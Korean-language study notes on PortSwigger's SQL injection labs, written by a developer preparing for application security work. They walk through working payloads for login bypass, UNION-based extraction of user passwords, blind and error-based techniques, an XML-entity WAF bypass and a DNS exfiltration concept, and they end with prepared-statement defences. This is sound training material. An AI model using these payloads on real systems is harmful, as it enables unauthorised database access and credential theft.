# PortSwigger — SQL Injection 학습 노트

> 외국계 은행 IT 개발 10년차 → 애플리케이션 보안(AppSec) 전환 준비
> 학습 도구: Burp Suite Community Edition
> 대상 주제: **SQL Injection**

---

## 목차

1. [SQLi 개요와 유형](#1-sqli-개요와-유형)
2. [기초 — WHERE 절 / 로그인 우회](#2-기초--where-절--로그인-우회)
3. [UNION 기반 공격](#3-union-기반-공격)
4. [Blind SQLi](#4-blind-sqli)
5. [Error-based SQLi](#5-error-based-sqli)
6. [필터 우회 (WAF Bypass)](#6-필터-우회-waf-bypass)
7. [DB별 문법 차이 정리](#7-db별-문법-차이-정리)
8. [따로 공부한 개념 하이라이트](#8-따로-공부한-개념-하이라이트)
9. [개발자 관점 교훈](#9-개발자-관점-교훈)

---

## 1. SQLi 개요와 유형

SQL injection은 사용자 입력이 **SQL 쿼리 문자열에 그대로 이어붙여질 때**, 입력이 쿼리 문법의 일부로 해석되어 발생한다. 데이터를 얻는 방식에 따라 유형이 나뉜다.

| 유형 | 데이터를 얻는 방법 | 난이도 |
|---|---|---|
| In-band (UNION) | 결과가 **화면에 직접** 출력 | ★ |
| Error-based | **에러 메시지**에 데이터가 노출 | ★★ |
| Blind - Boolean | 참/거짓에 따른 **응답 차이** | ★★★ |
| Blind - Error | 참/거짓에 따른 **에러 발생 여부** | ★★★ |
| Blind - Time | 참/거짓에 따른 **응답 시간 차이** | ★★★ |
| Blind - OOB | **외부 경로(DNS/HTTP)**로 신호/데이터 | ★★★★ (Collaborator 필요) |

---

## 2. 기초 — WHERE 절 / 로그인 우회

### WHERE 절 injection
원래 쿼리:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
페이로드 `' OR 1=1--`:
```sql
... WHERE category = 'Gifts' OR 1=1--' AND released = 1
```
- `'` → 문자열 닫기
- `OR 1=1` → 항상 참 → 모든 행 반환
- `--` → 뒤 조건(`AND released=1`) 주석 처리 → 미출시 제품까지 노출

> GET 파라미터면 주소창에서 직접 수정 가능. POST/쿠키/헤더면 Burp(Repeater) 필요.

### 로그인 우회
원래 쿼리:
```sql
SELECT * FROM users WHERE username = '입력' AND password = '입력'
```
username에 `administrator'--`:
```sql
... WHERE username = 'administrator'--' AND password = '...'
```
- `'` → 문자열 닫기, `--` → 비밀번호 조건 전체 주석 처리
- 비밀번호 없이 administrator로 로그인

---

## 3. UNION 기반 공격

UNION은 두 쿼리 결과를 합친다. **양쪽 컬럼 개수가 같아야** 동작.

### 3.1 컬럼 수 세기
```sql
' ORDER BY 1--   (정상)
' ORDER BY 2--   (정상)
' ORDER BY 3--   (에러) → 컬럼은 2개
```
또는:
```sql
' UNION SELECT NULL--            (에러)
' UNION SELECT NULL,NULL--       (정상) → 2개
```
> NULL은 모든 타입과 호환되어 "개수만" 셀 때 적합.

### 3.2 텍스트 컬럼 찾기
```sql
' UNION SELECT 'abc',NULL--   (1번 컬럼이 텍스트면 정상)
' UNION SELECT NULL,'abc'--   (2번 컬럼이 텍스트면 정상)
```

### 3.3 DB 버전 조회
```sql
-- MySQL/MSSQL
' UNION SELECT @@version,NULL--
-- Oracle
' UNION SELECT BANNER,NULL FROM v$version--
```

### 3.4 DB 내용 나열 (단계적 탐색)
```
1단계: 테이블 목록  → information_schema.tables (Oracle: all_tables)
2단계: 컬럼 목록    → information_schema.columns (Oracle: all_tab_columns)
3단계: 데이터 추출  → SELECT username,password FROM 테이블
```
```sql
-- non-Oracle
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_xxxx'--
' UNION SELECT username_xxx,password_xxx FROM users_xxxx--
```
> 테이블/컬럼명이 랜덤이라 **앞 결과를 다음 쿼리에 넣는** 탐색이 핵심.

---

## 4. Blind SQLi

결과가 화면에 안 보일 때, **참/거짓 신호**로 데이터를 한 글자씩 추론.

### 4.1 Conditional responses (응답 차이)
`TrackingId` 쿠키에 주입:
```sql
' AND '1'='1   → Welcome back 표시 (참)
' AND '1'='2   → 표시 안 됨 (거짓)
```
데이터 추출:
```sql
' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a
```
- 각 위치 × 각 글자를 Intruder **Cluster bomb**으로 대입
- `Welcome back` 뜨는 조합이 정답 → **Grep-Match**로 탐지

### 4.2 Conditional errors (에러 발생 여부)
신호가 전혀 없을 때, **일부러 에러를 만들어** 참/거짓 구분.
```sql
' || (SELECT CASE WHEN (조건) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
```
- 조건 참 → `1/0`(0으로 나누기) → **에러**
- 조건 거짓 → 빈 문자열 → 정상
- `WHERE username='administrator'` → 행이 있으면(존재하면) 에러
- Intruder 결과에서 **HTTP 500**인 행이 정답

### 4.3 Time delays (응답 시간)
응답·에러 신호가 다 막힐 때, **시간**을 신호로.
```sql
'||(SELECT CASE WHEN (조건) THEN pg_sleep(10) ELSE pg_sleep(0) END)--
```
- 참 → 10초 지연 / 거짓 → 즉시 응답
- 10초는 네트워크 흔들림과 구분되는 명확한 신호(PoC)

Stacked query 버전 (`;`로 새 쿼리 추가):
```
x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--
```
- `%3B` = `;` URL 인코딩 (쿠키에서 `;`은 구분자라 잘림 방지)

### 4.4 Out-of-band (OOB) — 개념 이해
- **interaction**: DNS 요청을 발생시켜 "실행됨"만 확인
- **exfiltration**: DNS 주소 서브도메인에 데이터를 실어 유출
```
secret123.<Collaborator주소>  ← 서브도메인에 비밀번호
```
> **Burp Collaborator(Pro 전용)** 필요 → Community로는 실습 어려움, 개념만 이해.

---

## 5. Error-based SQLi

상세 에러 메시지가 노출될 때, **타입 변환 오류**로 데이터를 에러에 실어 추출.
```sql
' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```
- `CAST('administrator' AS int)` → 문자를 정수로 변환 불가 → 에러
- 에러 메시지: `invalid input syntax for type integer: "administrator"` → **값이 그대로 노출**
- `1=`은 `AND` 뒤에 올 boolean 문법을 맞추는 장치
- Blind보다 **훨씬 빠름** (한 글자씩이 아니라 값 통째로)

---

## 6. 필터 우회 (WAF Bypass)

### XML 엔티티 인코딩 우회
요청이 XML이고 WAF가 `UNION`/`SELECT`를 차단할 때:
```xml
<storeId><@hex_entities>1 UNION SELECT username||'~'||password FROM users</@hex_entities></storeId>
```
- **WAF**: 인코딩된 `&#x53;...`를 보고 "SELECT 아님" → 통과
- **XML 파서**: `&#x53;`을 `S`로 복원 → 쿼리에 `SELECT` 실행
- 둘의 해석 차이를 이용

> **Hackvertor** 확장(BApp Store 무료)으로 `<@hex_entities>` 태그 사용.
> - `hex_entities`: `&#x53;` (16진수 XML 엔티티)
> - `dec_entities`: `&#83;` (10진수)
> - 태그 안 내용을 **전송 직전 자동 인코딩** (화면엔 원본 유지)
> - URL 인코딩(`%53`)은 XML 파서가 복원 못 해서 안 됨

---

## 7. DB별 문법 차이 정리

페이로드는 **대상 DB에 맞춰야** 한다. 복붙 금지.

| 항목 | MySQL | MSSQL | Oracle | PostgreSQL |
|---|---|---|---|---|
| 주석 | `#` 또는 `-- `(공백) | `--` | `--` | `--` |
| 버전 | `@@version` | `@@version` | `v$version` | `version()` |
| 더미 테이블 | 불필요 | 불필요 | **`FROM dual` 필수** | 불필요 |
| 테이블 목록 | `information_schema.tables` | `information_schema.tables` | `all_tables` | `information_schema.tables` |
| 문자열 연결 | `CONCAT()` | `+` | `\|\|` | `\|\|` |
| 지연 | `SLEEP(10)` | `WAITFOR DELAY '0:0:10'` | `dbms_pipe.receive_message` | `pg_sleep(10)` |

> **DB 핑거프린팅**: `(SELECT '')` 는 에러인데 `(SELECT '' FROM dual)`은 정상 → Oracle. 문법 반응으로 DB 종류를 먼저 알아낸다.

---

## 8. 따로 공부한 개념 하이라이트

### 🔹 주석(`--`)의 역할
입력 뒤의 원래 쿼리 잔여분(닫는 따옴표, `AND` 조건 등)을 무력화. `'`로 문자열 닫고 `--`로 뒤를 잘라내는 게 기본 문법.

### 🔹 따옴표 짝 맞추기
- `'` 1개 → 짝 안 맞음(홀수) → 에러
- `''` 2개 → 짝 맞음(짝수) → 정상
- 이 반응 차이로 "입력이 쿼리에 끼어든다 = injection 가능" 확인.

### 🔹 CASE WHEN + 1/0
"조건이 참일 때만 일부러 에러(0으로 나누기)"를 내는 스위치. 참=에러, 거짓=정상. 직관과 반대인 건 **참일 때 실행되는 코드가 에러 코드**이기 때문.

### 🔹 CASE가 실행되는 조건
`SELECT ... FROM users WHERE ...`는 **조회된 행이 있어야** CASE가 실행됨. 행 0개면 CASE 자체가 안 돌아감 → "존재 여부" 테스트에 활용.

### 🔹 CAST와 타입 오류
문자를 정수로 변환 실패 시 에러 메시지에 **변환하려던 값이 노출**됨. 이를 데이터 유출 통로로 사용.

### 🔹 Stacked query (`;`)
`;`로 **완전히 새로운 쿼리**를 추가 실행. `SELECT`뿐 아니라 `DELETE`/`DROP`도 가능해 특히 위험. 쿠키에선 `;`이 구분자라 `%3B`로 인코딩.

### 🔹 Out-of-band (OOB / OAST)
응답·에러·시간 신호가 전부 막힐 때, 서버가 **외부로 신호(DNS/HTTP)를 보내게** 만들어 확인/유출. DNS는 방화벽을 잘 통과해 유리.

### 🔹 Parser differential (파서 차이)
WAF와 XML 파서가 **같은 입력을 다르게 해석**하는 틈. 엔티티 인코딩이 대표 사례.

---

## 9. 개발자 관점 교훈

| 취약점 | 안전한 구현 |
|---|---|
| 입력을 쿼리 문자열에 직접 연결 | **Prepared Statement(파라미터 바인딩)** — 입력과 쿼리 구조 분리 |
| ORM에서 raw query 사용 | 파라미터 바인딩 API 사용 (JPA `?`, named parameter) |
| 상세 에러 메시지 노출 | 사용자에겐 **일반 메시지**, 상세는 서버 로그에만 |
| WAF 키워드 필터만 의존 | 블랙리스트는 우회 가능 → **근본 방어는 Prepared Statement** |
| 과도한 DB 계정 권한 | **최소 권한** (information_schema 접근·DDL 제한) |
| stacked query 허용 설정 | 다중 문장 실행 비활성화 |

> **핵심 원칙**: 모든 SQLi 유형의 근본 원인은 "입력이 쿼리 코드의 일부가 되는 것". Prepared Statement로 이 결합을 끊으면 유형과 무관하게 방어된다.

---

## SQLi 진행 현황

- [x] WHERE clause (retrieve hidden data)
- [x] Login bypass
- [x] UNION — number of columns
- [x] UNION — column containing text
- [x] UNION — retrieving data from other tables
- [x] UNION — database version (Oracle / MySQL / MSSQL)
- [x] UNION — listing database contents (non-Oracle / Oracle)
- [x] Blind — conditional responses
- [x] Blind — conditional errors
- [x] Visible error-based
- [x] Blind — time delays
- [x] Blind — time delays + info retrieval
- [x] SQLi with filter bypass via XML encoding
- [ ] Blind — OOB interaction (개념 이해, Collaborator 필요)
- [ ] Blind — OOB data exfiltration (개념 이해, Collaborator 필요)

**다음 주제**: Path traversal → OS command injection → SSRF → XSS → XXE → JWT

---

> ⚠️ 본 노트의 모든 기법은 PortSwigger Web Security Academy의 **허가된 실습 환경**에서만 사용함.
> 허가 없이 타 시스템에 테스트하는 것은 불법임.
